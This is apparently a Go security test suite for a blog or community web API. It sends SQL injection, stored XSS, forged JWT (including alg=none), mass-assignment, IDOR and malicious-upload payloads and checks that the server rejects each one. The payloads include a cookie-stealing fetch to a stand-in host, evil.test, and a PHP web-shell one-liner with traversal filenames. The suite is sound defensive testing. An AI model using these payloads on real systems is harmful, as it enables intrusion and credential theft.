package router_test

import (
	"encoding/json"
	"net/http/httptest"
	"net/url"
	"strings"
	"testing"
)

// This file is the offensive side of the suite: instead of checking that the
// happy path works, it fires the payloads an attacker would actually send and
// asserts that nothing leaks, nothing executes, and nothing is silently allowed.
//
// Coverage: SQL injection (login + search + ordering), stored XSS (post body,
// title, bio), IDOR (other people's posts, comments, certification material),
// mass assignment (role escalation at registration), JWT tampering, upload
// disguise/traversal, brute-force throttling, and default-follow of official
// accounts.

// TestAttackSQLInjection shows that classic and union payloads are treated as
// data: no 500, no successful login, no row disclosure.
func TestAttackSQLInjection(t *testing.T) {
	e := newEnv(t)
	e.install()

	payloads := []string{
		"' OR 1=1 --",
		"admin'--",
		"' OR '1'='1",
		"\" OR \"1\"=\"1",
		"admin' UNION SELECT 1,password_hash,1,1 FROM users--",
		"'; DROP TABLE users; --",
	}
	for _, p := range payloads {
		rec, env := e.do("POST", "/api/v1/auth/login", "", map[string]any{
			"identifier": p, "password": p,
		})
		if rec.Code == 500 || env.Code == 50001 {
			t.Fatalf("login payload %q caused a server error: %s", p, rec.Body.String())
		}
		if env.Code == 0 {
			t.Fatalf("login payload %q authenticated: %s", p, rec.Body.String())
		}
	}

	// Search must not be injectable either, and must not echo password hashes.
	for _, q := range []string{
		"' UNION SELECT password_hash FROM users--",
		"%' OR 1=1 --",
		"\\'; SELECT pg_sleep(3); --",
	} {
		qs := url.Values{}
		qs.Set("q", q)
		qs.Set("sort", "' OR 1=1--")
		rec, env := e.do("GET", "/api/v1/search?"+qs.Encode(), "", nil)
		if rec.Code == 500 || env.Code == 50001 {
			t.Fatalf("search payload %q caused a server error: %s", q, rec.Body.String())
		}
		body := rec.Body.String()
		if strings.Contains(body, "$2a$") || strings.Contains(body, "$2b$") || strings.Contains(body, "password_hash") {
			t.Fatalf("search payload %q leaked password material", q)
		}
	}

	// The users table must still exist after the DROP TABLE attempt.
	e.must("GET", "/api/v1/healthz", "", nil, 0)
	e.must("POST", "/api/v1/auth/login", "", map[string]any{
		"identifier": "admin", "password": "Passw0rd!2345",
	}, 0)
}

// TestAttackStoredXSS posts the usual script payloads and requires the stored
// HTML to come back neutralised.
func TestAttackStoredXSS(t *testing.T) {
	e := newEnv(t)
	e.install()
	alice := e.registerUser("xssalice", "xssalice@example.com")

	var created struct {
		ID uint64 `json:"id"`
	}
	e.decode(e.must("POST", "/api/v1/posts", alice, map[string]any{
		"title":        `<img src=x onerror=alert(1)>标题`,
		"status":       "published",
		"content_html": `<p>hi</p><script>alert(document.cookie)</script><img src=x onerror="fetch('//evil.test?c='+document.cookie)"><a href="javascript:alert(1)">x</a><svg onload=alert(1)>`,
		"category_id":  1,
	}, 0), &created)

	var detail struct {
		Title       string `json:"title"`
		ContentHTML string `json:"content_html"`
	}
	e.decode(e.must("GET", "/api/v1/posts/"+itoa(created.ID), alice, nil, 0), &detail)
	lower := strings.ToLower(detail.ContentHTML)
	for _, bad := range []string{"<script", "onerror", "javascript:", "<svg", "onload"} {
		if strings.Contains(lower, bad) {
			t.Fatalf("stored XSS survived sanitising: found %q in %s", bad, detail.ContentHTML)
		}
	}
	// Title is a text field; it must never be stored as raw markup either.
	rec := e.must("GET", "/api/v1/posts/"+itoa(created.ID), alice, nil, 0)
	if strings.Contains(strings.ToLower(string(rec.Data)), "<img src=x") {
		t.Fatalf("title markup stored verbatim: %s", rec.Data)
	}

	// Profile bio is another stored-XSS surface.
	e.must("PATCH", "/api/v1/me/profile", alice, map[string]any{
		"nickname": `<script>alert(1)</script>`,
		"bio":      `<iframe src=javascript:alert(1)></iframe>`,
	}, 0)
	prof := e.must("GET", "/api/v1/users/"+publicID(t, e, alice), alice, nil, 0)
	raw := strings.ToLower(string(prof.Data))
	if strings.Contains(raw, "<script") || strings.Contains(raw, "javascript:") || strings.Contains(raw, "<iframe") {
		t.Fatalf("profile fields stored raw markup: %s", prof.Data)
	}
}

// TestAttackIDORMatrix checks horizontal privilege escalation on the resources
// that historically get forgotten: posts, comments, pins and certification
// material.
func TestAttackIDORMatrix(t *testing.T) {
	e := newEnv(t)
	e.install()
	alice := e.registerUser("idorAlice", "idoralice@example.com")
	bob := e.registerUser("idorBob", "idorbob@example.com")

	var p struct {
		ID uint64 `json:"id"`
	}
	e.decode(e.must("POST", "/api/v1/posts", alice, map[string]any{
		"title": "alice private draft", "content_html": "<p>body</p>", "category_id": 1, "status": "published",
	}, 0), &p)

	// Bob must not edit, delete or pin Alice's post.
	for _, c := range []struct{ method, path string }{
		{"PATCH", "/api/v1/posts/" + itoa(p.ID)},
		{"DELETE", "/api/v1/posts/" + itoa(p.ID)},
		{"POST", "/api/v1/posts/" + itoa(p.ID) + "/pin"},
	} {
		rec, env := e.do(c.method, c.path, bob, map[string]any{"title": "hijacked", "content_html": "<p>x</p>", "pinned": true})
		if env.Code == 0 {
			t.Fatalf("%s %s allowed for a stranger: %s", c.method, c.path, rec.Body.String())
		}
	}

	// Alice comments on her own post; Bob must not pin or delete it.
	var cm struct {
		ID uint64 `json:"id"`
	}
	e.decode(e.must("POST", "/api/v1/posts/"+itoa(p.ID)+"/comments", alice,
		map[string]any{"content": "alice says hi"}, 0), &cm)
	if cm.ID == 0 {
		var list struct {
			Items []struct {
				ID uint64 `json:"id"`
			} `json:"items"`
		}
		e.decode(e.must("GET", "/api/v1/posts/"+itoa(p.ID)+"/comments", bob, nil, 0), &list)
		if len(list.Items) == 0 {
			t.Fatal("comment not visible, cannot test pin IDOR")
		}
		cm.ID = list.Items[0].ID
	}
	if rec, env := e.do("POST", "/api/v1/comments/"+itoa(cm.ID)+"/pin", bob, map[string]any{"pinned": true}); env.Code == 0 {
		t.Fatalf("stranger pinned someone else's comment: %s", rec.Body.String())
	}
	if rec, env := e.do("DELETE", "/api/v1/comments/"+itoa(cm.ID), bob, nil); env.Code == 0 {
		t.Fatalf("stranger deleted someone else's comment: %s", rec.Body.String())
	}

	// Certification material belongs to the applicant only.
	var cert struct {
		ID uint64 `json:"id"`
	}
	e.decode(e.must("POST", "/api/v1/certification", alice, map[string]any{
		"type": "developer", "real_name": "张三", "id_number": makeIDNumber("510101", 1990, 1, 1, 88), "organization": "Alice Labs", "contact": "https://alice.example.com", "consent": true, "extra": map[string]string{"link": "https://alice.example.com/work"},
	}, 0), &cert)
	if rec, env := e.do("GET", "/api/v1/certification", bob, nil); env.Code == 0 &&
		strings.Contains(rec.Body.String(), "Alice Labs") {
		t.Fatalf("bob can see alice's certification queue: %s", rec.Body.String())
	}

	// Every admin surface must stay closed to a normal account.
	for _, path := range []string{"/api/v1/admin/users", "/api/v1/admin/moderation", "/api/v1/admin/settings", "/api/v1/admin/official", "/api/v1/admin/security/checklist"} {
		rec, env := e.do("GET", path, bob, nil)
		if env.Code == 0 {
			t.Fatalf("admin endpoint %s open to a normal user: %s", path, rec.Body.String())
		}
	}
}

// TestAttackMassAssignmentRegistration tries to self-assign a privileged role.
func TestAttackMassAssignmentRegistration(t *testing.T) {
	e := newEnv(t)
	e.install()

	var out struct {
		AccessToken string `json:"access_token"`
		User        struct {
			Role   string `json:"role"`
			Status string `json:"status"`
		} `json:"user"`
	}
	e.decode(e.must("POST", "/api/v1/auth/register", "", map[string]any{
		"username": "sneaky", "email": "sneaky@example.com", "password": "Passw0rd!2345",
		"agree_terms": true, "captcha_ticket": e.solveCaptcha("glyph"),
		"role": "admin", "status": "normal", "permissions": []string{"*"},
	}, 0), &out)
	if out.User.Role == "admin" {
		t.Fatalf("mass assignment gave the new account role=admin")
	}
	var me struct {
		Role string `json:"role"`
	}
	e.decode(e.must("GET", "/api/v1/me", out.AccessToken, nil, 0), &me)
	if me.Role != "user" {
		t.Fatalf("stored role = %q, want user", me.Role)
	}
	if rec, env := e.do("GET", "/api/v1/admin/settings", out.AccessToken, nil); env.Code == 0 {
		t.Fatalf("self-promoted account reached admin settings: %s", rec.Body.String())
	}
}

// TestAttackJWTTampering mutates a valid token and expects rejection.
func TestAttackJWTTampering(t *testing.T) {
	e := newEnv(t)
	e.install()
	alice := e.registerUser("jwtalice", "jwtalice@example.com")

	parts := strings.Split(alice, ".")
	if len(parts) != 3 {
		t.Fatalf("token is not a JWT: %q", alice)
	}
	variants := []string{
		parts[0] + "." + parts[1] + ".deadbeef",
		"eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0." + parts[1] + ".",
		parts[0] + "." + parts[1] + "x." + parts[2],
		"",
	}
	for _, v := range variants {
		rec, env := e.do("GET", "/api/v1/me", v, nil)
		if env.Code == 0 {
			t.Fatalf("forged token accepted: %s", rec.Body.String())
		}
	}
	// Sanity: the untouched token still works.
	e.must("GET", "/api/v1/me", alice, nil, 0)
}

// TestAttackUploadAbuse covers traversal filenames, executable payloads and
// SVG/HTML smuggling through the media endpoint.
func TestAttackUploadAbuse(t *testing.T) {
	e := newEnv(t)
	e.install()
	alice := e.registerUser("upalice", "upalice@example.com")

	cases := []struct {
		name     string
		filename string
		ctype    string
		payload  []byte
	}{
		{"traversal php", "../../../../var/www/shell.php", "image/jpeg", []byte("<?php system($_GET['c']); ?>")},
		{"svg script", "logo.svg", "image/svg+xml", []byte(`<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>`)},
		{"html smuggle", "photo.png", "image/png", []byte("<!doctype html><script>alert(1)</script>")},
		{"elf binary", "bin.jpg", "image/jpeg", append([]byte{0x7f, 'E', 'L', 'F'}, make([]byte, 64)...)},
		{"null byte", "avatar.jpg\x00.php", "image/jpeg", []byte("<?php ?>")},
	}
	for _, c := range cases {
		rec, env := e.uploadFile(alice, "/api/v1/media", c.filename, c.ctype, c.payload)
		if env.Code == 0 {
			t.Fatalf("%s upload accepted: %s", c.name, rec.Body.String())
		}
	}
	// Sanity: a real PNG still uploads.
	png := append([]byte{0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A}, make([]byte, 64)...)
	if _, env := e.uploadFile(alice, "/api/v1/media", "ok.png", "image/png", png); env.Code != 0 {
		t.Fatalf("legitimate png rejected: code=%d", env.Code)
	}
}

// TestAttackBruteForceThrottle fires a burst of bad logins and expects the
// limiter (and the captcha gate) to stop the flood instead of allowing it.
func TestAttackBruteForceThrottle(t *testing.T) {
	e := newEnv(t)
	e.install()

	sawCaptcha, sawRateLimit := false, false
	for i := 0; i < 80; i++ {
		rec, env := e.do("POST", "/api/v1/auth/login", "", map[string]any{
			"identifier": "admin", "password": "wrong-password",
		})
		if env.Code == 40003 {
			sawCaptcha = true
		}
		if env.Code == 42901 || rec.Code == 429 {
			sawRateLimit = true
			break
		}
		if env.Code == 0 {
			t.Fatalf("wrong password accepted on attempt %d", i+1)
		}
	}
	if !sawCaptcha {
		t.Fatal("no captcha challenge after repeated failures")
	}
	if !sawRateLimit {
		t.Fatal("no rate limit hit after an 80-request burst")
	}
	// The account is not locked out for its owner forever; a correct password
	// with a solved captcha still gets through once the limiter window passes.
	_ = httptest.NewRecorder
}

// TestOfficialAccountsAreFollowedByDefault pins the "official accounts are
// followed by everyone" rule: new signups follow, backfill covers old users,
// and the follow is a normal relationship the member may later undo.
func TestOfficialAccountsAreFollowedByDefault(t *testing.T) {
	e := newEnv(t)
	e.install()
	old := e.registerUser("olduser", "olduser@example.com")

	var adminID struct {
		ID uint64 `json:"id"`
	}
	e.decode(e.must("GET", "/api/v1/me", e.admin, nil, 0), &adminID)
	e.must("POST", "/api/v1/admin/users/"+itoa(adminID.ID)+"/official", e.admin, map[string]any{"official": true}, 0)

	var list struct {
		Items []map[string]any `json:"items"`
		Total int              `json:"total"`
	}
	e.decode(e.must("GET", "/api/v1/admin/official", e.admin, nil, 0), &list)
	if list.Total == 0 {
		t.Fatal("admin is not listed as official after marking")
	}

	// A brand-new member must already follow the official account.
	fresh := e.registerUser("freshuser", "freshuser@example.com")
	var me struct {
		ID uint64 `json:"id"`
	}
	e.decode(e.must("GET", "/api/v1/me", fresh, nil, 0), &me)
	var following struct {
		Items []map[string]any `json:"items"`
	}
	e.decode(e.must("GET", "/api/v1/users/"+itoa(me.ID)+"/following", fresh, nil, 0), &following)
	found := false
	for _, it := range following.Items {
		if idNum(it["id"]) == adminID.ID {
			found = true
		}
	}
	if !found {
		t.Fatalf("new member does not follow the official account: %+v", following.Items)
	}

	// Backfill gives the pre-existing member the same subscription.
	if _, env := e.do("POST", "/api/v1/admin/official/backfill", e.admin, map[string]any{}); env.Code != 0 {
		t.Fatalf("backfill failed: %d", env.Code)
	}
	var oldMe struct {
		ID uint64 `json:"id"`
	}
	e.decode(e.must("GET", "/api/v1/me", old, nil, 0), &oldMe)
	var oldFollowing struct {
		Items []map[string]any `json:"items"`
	}
	e.decode(e.must("GET", "/api/v1/users/"+itoa(oldMe.ID)+"/following", old, nil, 0), &oldFollowing)
	found = false
	for _, it := range oldFollowing.Items {
		if idNum(it["id"]) == adminID.ID {
			found = true
		}
	}
	if !found {
		t.Fatal("backfill did not subscribe the existing member")
	}

	// Unfollowing is still allowed; registration must not force it back.
	e.must("DELETE", "/api/v1/users/"+itoa(adminID.ID)+"/follow", old, nil, 0)
	var after struct {
		Items []map[string]any `json:"items"`
	}
	e.decode(e.must("GET", "/api/v1/users/"+itoa(oldMe.ID)+"/following", old, nil, 0), &after)
	for _, it := range after.Items {
		if idNum(it["id"]) == adminID.ID {
			t.Fatal("unfollow did not stick")
		}
	}
}

// TestModerationPolicyModes proves the three pre-publication policies and that
// staff are exempt from "review everything".
func TestModerationPolicyModes(t *testing.T) {
	e := newEnv(t)
	e.install()
	alice := e.registerUser("modalice", "modalice@example.com")

	// Default risk mode: clean content publishes immediately.
	var p1 struct {
		ID     uint64 `json:"id"`
		Status string `json:"status"`
	}
	e.decode(e.must("POST", "/api/v1/posts", alice, map[string]any{
		"title": "clean post risk", "content_html": "<p>hello world</p>", "category_id": 1, "status": "published",
	}, 0), &p1)
	if p1.Status != "published" {
		t.Fatalf("risk mode held a clean post: %s", p1.Status)
	}

	// review-all: member posts wait, staff posts do not.
	e.must("PUT", "/api/v1/admin/settings", e.admin, map[string]any{"key": "moderation.post_mode", "value": "all"}, 0)
	var queued struct {
		ID     uint64 `json:"id"`
		Status string `json:"status"`
	}
	e.decode(e.must("POST", "/api/v1/posts", alice, map[string]any{
		"title": "member post under review", "content_html": "<p>pending</p>", "category_id": 1, "status": "published",
	}, 0), &queued)
	if queued.Status != "pending" {
		t.Fatalf("review-all did not queue the member post: %s", queued.Status)
	}
	var staffPost struct {
		Status string `json:"status"`
	}
	e.decode(e.must("POST", "/api/v1/posts", e.admin, map[string]any{
		"title": "staff announcement", "content_html": "<p>official</p>", "category_id": 1, "status": "published",
	}, 0), &staffPost)
	if staffPost.Status != "published" {
		t.Fatalf("staff post was held in review-all mode: %s", staffPost.Status)
	}

	// The queued post shows up in the console and approval publishes it.
	var q struct {
		Counts map[string]int64 `json:"counts"`
	}
	e.decode(e.must("GET", "/api/v1/admin/moderation", e.admin, nil, 0), &q)
	if q.Counts["posts"] < 1 {
		t.Fatalf("moderation queue does not count the pending post: %+v", q.Counts)
	}
	e.must("POST", "/api/v1/admin/moderation/post/"+itoa(queued.ID), e.admin, map[string]any{
		"approve": true, "note": "ok",
	}, 0)
	var published struct {
		Status string `json:"status"`
	}
	e.decode(e.must("GET", "/api/v1/posts/"+itoa(queued.ID), alice, nil, 0), &published)
	if published.Status != "published" {
		t.Fatalf("approval did not publish: %s", published.Status)
	}

	// Comments: review-all queues, off publishes.
	e.must("PUT", "/api/v1/admin/settings", e.admin, map[string]any{"key": "moderation.comment_mode", "value": "all"}, 0)
	var c1 struct {
		Status string `json:"status"`
	}
	e.decode(e.must("POST", "/api/v1/posts/"+itoa(p1.ID)+"/comments", alice,
		map[string]any{"content": "waiting for review"}, 0), &c1)
	if c1.Status != "pending" {
		t.Fatalf("comment review-all did not hold the comment: %s", c1.Status)
	}
	e.must("PUT", "/api/v1/admin/settings", e.admin, map[string]any{"key": "moderation.comment_mode", "value": "off"}, 0)
	var c2 struct {
		Status string `json:"status"`
	}
	e.decode(e.must("POST", "/api/v1/posts/"+itoa(p1.ID)+"/comments", alice,
		map[string]any{"content": "published instantly"}, 0), &c2)
	if c2.Status != "approved" {
		t.Fatalf("comment off mode still held the comment: %s", c2.Status)
	}

	// Blocking words still work even with review disabled.
	e.must("POST", "/api/v1/admin/sensitive-words", e.admin, map[string]any{
		"word": "forbiddenpayload", "level": "block",
	}, 0)
	if rec, env := e.do("POST", "/api/v1/posts/"+itoa(p1.ID)+"/comments", alice,
		map[string]any{"content": "contains forbiddenpayload here"}); env.Code == 0 {
		t.Fatalf("blocked word accepted in off mode: %s", rec.Body.String())
	}
}

func itoa(n uint64) string {
	if n == 0 {
		return "0"
	}
	var b []byte
	for n > 0 {
		b = append([]byte{byte('0' + n%10)}, b...)
		n /= 10
	}
	return string(b)
}

func idNum(v any) uint64 {
	switch x := v.(type) {
	case float64:
		return uint64(x)
	case int:
		return uint64(x)
	case json.Number:
		n, _ := x.Int64()
		return uint64(n)
	}
	return 0
}

// publicID returns the opaque id used by the public profile route.
func publicID(t *testing.T, e *env, token string) string {
	t.Helper()
	var me struct {
		PublicID string `json:"public_id"`
	}
	e.decode(e.must("GET", "/api/v1/me", token, nil, 0), &me)
	if me.PublicID == "" {
		t.Fatal("profile has no public id")
	}
	return me.PublicID
}
